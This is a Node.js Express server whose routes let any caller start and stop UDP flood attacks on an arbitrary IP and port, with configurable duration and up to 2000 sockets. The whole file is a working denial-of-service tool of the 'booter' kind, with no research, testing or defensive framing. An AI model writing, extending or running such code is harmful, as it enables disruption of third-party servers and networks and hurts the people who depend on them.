const express = require('express');
const dgram = require('dgram');

const app = express();
app.use(express.json());

// Attack storage
const activeAttacks = new Map();

// ============================================
// WORKING UDP FLOOD FUNCTION
// ============================================
function startUDPFlood(ip, port, duration, threads) {
    const endTime = Date.now() + (duration * 1000);
    const payload = Buffer.from([0x16, 0x9e, 0x56]);
    
    console.log(`💀 ATTACK: ${ip}:${port} for ${duration}s with ${threads} threads`);
    
    let packetCount = 0;
    let sockets = [];
    let isRunning = true;
    
    // Create sockets
    for (let i = 0; i < threads; i++) {
        const socket = dgram.createSocket('udp4');
        socket.on('error', () => {});
        sockets.push(socket);
    }
    
    // Send function
    function sendLoop() {
        if (!isRunning || Date.now() >= endTime) {
            // Cleanup
            for (const sock of sockets) {
                try { sock.close(); } catch(e) {}
            }
            console.log(`✅ Attack done: ${packetCount} packets sent`);
            return;
        }
        
        // Send packets
        for (const socket of sockets) {
            for (let j = 0; j < 100; j++) {
                socket.send(payload, port, ip, (err) => {
                    if (!err) packetCount++;
                });
            }
        }
        
        setImmediate(sendLoop);
    }
    
    // Start sending
    sendLoop();
    
    // Store attack
    const attackId = `${ip}:${port}`;
    activeAttacks.set(attackId, {
        stop: () => { isRunning = false; },
        startTime: Date.now(),
        endTime: endTime
    });
    
    // Auto cleanup after duration
    setTimeout(() => {
        activeAttacks.delete(attackId);
        isRunning = false;
    }, duration * 1000);
}

// ============================================
// ROUTES
// ============================================

app.get('/', (req, res) => {
    res.json({ name: 'UDP API', status: 'online' });
});

app.get('/health', (req, res) => {
    res.json({ status: 'healthy', active: activeAttacks.size });
});

app.post('/attack', (req, res) => {
    try {
        const { ip, port, duration = 30, threads = 500 } = req.body;
        
        if (!ip || !port) {
            return res.status(400).json({ success: false, error: 'Missing ip or port' });
        }
        
        const portNum = parseInt(port);
        const durationNum = Math.min(parseInt(duration), 300);
        const threadsNum = Math.min(parseInt(threads), 2000);
        
        // Start attack
        startUDPFlood(ip, portNum, durationNum, threadsNum);
        
        // Send response
        res.json({
            success: true,
            message: `Attack started on ${ip}:${portNum}`,
            target: ip,
            port: portNum,
            duration: durationNum,
            threads: threadsNum
        });
        
    } catch (err) {
        res.status(500).json({ success: false, error: err.message });
    }
});

app.post('/stop', (req, res) => {
    const { ip, port } = req.body;
    const attackId = `${ip}:${port}`;
    
    if (activeAttacks.has(attackId)) {
        activeAttacks.get(attackId).stop();
        activeAttacks.delete(attackId);
        res.json({ success: true, message: 'Attack stopped' });
    } else {
        res.json({ success: false, message: 'No active attack' });
    }
});

app.get('/stats', (req, res) => {
    res.json({
        active_attacks: activeAttacks.size,
        uptime: process.uptime()
    });
});

// ============================================
// START
// ============================================
const PORT = process.env.PORT || 8080;
app.listen(PORT, '0.0.0.0', () => {
    console.log(`🚀 Server running on port ${PORT}`);
});
